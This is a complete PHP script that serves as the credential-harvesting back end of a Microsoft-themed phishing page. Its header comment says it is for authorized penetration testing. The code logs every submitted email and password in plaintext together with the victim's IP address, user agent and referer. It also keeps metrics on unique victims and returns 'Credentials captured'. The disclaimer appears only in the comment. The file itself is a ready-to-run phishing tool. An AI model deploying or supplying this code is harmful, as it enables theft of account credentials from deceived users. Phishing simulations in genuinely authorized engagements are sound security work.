<?php
/*
 * Microsoft Phishing - Credential Capture Handler
 * FOR AUTHORIZED PENETRATION TESTING ONLY
 * 
 * This script captures credentials submitted through the phishing page
 * and logs them for analysis during security assessments.
 * 
 * REQUIRES: Proper authorization and signed engagement letter
 */

// Security headers
header('Content-Type: application/json');
header('X-Robots-Tag: noindex, nofollow');

// Configuration
$LOG_FILE = 'logs/credentials.txt';
$METRICS_FILE = 'logs/metrics.json';
$ALLOWED_METHODS = ['POST'];

// Ensure logs directory exists with proper permissions
if (!file_exists('logs')) {
    mkdir('logs', 0700, true);
}

// Only accept POST requests
if (!in_array($_SERVER['REQUEST_METHOD'], $ALLOWED_METHODS)) {
    http_response_code(405);
    echo json_encode(['error' => 'Method not allowed']);
    exit;
}

// Get POST data
$json = file_get_contents('php://input');
$data = json_decode($json, true);

// Validate required fields
if (!isset($data['email']) || !isset($data['password'])) {
    http_response_code(400);
    echo json_encode(['error' => 'Missing required fields']);
    exit;
}

// Get additional metadata
$ip_address = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
$user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
$referer = $_SERVER['HTTP_REFERER'] ?? 'direct';
$timestamp = date('Y-m-d H:i:s');

// Build log entry
$log_entry = [
    'timestamp' => $timestamp,
    'email' => $data['email'],
    'password' => $data['password'],
    'ip' => $ip_address,
    'user_agent' => $user_agent,
    'referer' => $referer
];

// Format for text log (easy to read)
$log_line = sprintf(
    "[%s] EMAIL: %s | PASS: %s | IP: %s | UA: %s | REFERER: %s\n",
    $timestamp,
    $data['email'],
    $data['password'],
    $ip_address,
    $user_agent,
    $referer
);

// Append to log file
file_put_contents($LOG_FILE, $log_line, FILE_APPEND | LOCK_EX);

// Update metrics
updateMetrics($data['email'], $ip_address);

// Send success response
http_response_code(200);
echo json_encode([
    'status' => 'success',
    'message' => 'Credentials captured'
]);

function updateMetrics($email, $ip) {
    global $METRICS_FILE;
    
    $metrics = [];
    if (file_exists($METRICS_FILE)) {
        $metrics = json_decode(file_get_contents($METRICS_FILE), true) ?: [];
    }
    
    // Initialize metrics structure
    if (!isset($metrics['total_submissions'])) {
        $metrics['total_submissions'] = 0;
        $metrics['unique_users'] = [];
        $metrics['unique_ips'] = [];
        $metrics['first_submission'] = date('Y-m-d H:i:s');
    }
    
    // Update counters
    $metrics['total_submissions']++;
    $metrics['last_submission'] = date('Y-m-d H:i:s');
    
    // Track unique users
    if (!in_array($email, $metrics['unique_users'])) {
        $metrics['unique_users'][] = $email;
    }
    
    // Track unique IPs
    if (!in_array($ip, $metrics['unique_ips'])) {
        $metrics['unique_ips'][] = $ip;
    }
    
    // Calculate success rate (unique users / total submissions)
    $metrics['unique_user_count'] = count($metrics['unique_users']);
    $metrics['unique_ip_count'] = count($metrics['unique_ips']);
    
    // Save metrics
    file_put_contents($METRICS_FILE, json_encode($metrics, JSON_PRETTY_PRINT), LOCK_EX);
}
?>
